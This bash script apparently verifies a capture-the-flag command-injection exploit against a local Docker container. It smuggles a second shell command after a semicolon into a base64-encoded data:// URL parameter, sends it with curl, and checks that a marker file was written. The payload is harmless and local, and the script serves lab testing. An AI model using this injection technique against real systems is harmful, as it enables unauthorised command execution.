#!/usr/bin/env bash
set -euo pipefail

CONTAINER="${SC_CONTAINER:-ctf-safe-content}"
URL="http://127.0.0.1:${SC_PORT:-18080}/"
EXPECTED="SC_REPRO_OK"

MARKER="/tmp/sc_repro_$(date +%s%N)_$$.txt"

# 1. Verify the marker does not exist
docker exec "$CONTAINER" test ! -e "$MARKER"
echo "BEFORE=ABSENT"

# 2. Build a harmless local CTF payload
PAYLOAD="HELLO; printf $EXPECTED > $MARKER; #"
ENC=$(printf '%s' "$PAYLOAD" | base64 -w0)
ENC=${ENC//+/%2B}

# 3. Send the HTTP request
STATUS=$(curl -sS -G \
    --data-urlencode "url=data://text@localhost/plain,${ENC}" \
    -o /dev/null \
    -w '%{http_code}' \
    "$URL")

echo "HTTP_STATUS=$STATUS"
test "$STATUS" = "200"

# 4. Verify the actual result
ACTUAL=$(docker exec "$CONTAINER" cat "$MARKER")

echo "EXPECTED=$EXPECTED"
echo "ACTUAL=$ACTUAL"

if [ "$ACTUAL" = "$EXPECTED" ]; then
    echo "EXPLOIT_VERIFIED=YES"
else
    echo "EXPLOIT_VERIFIED=NO"
    exit 1
fi
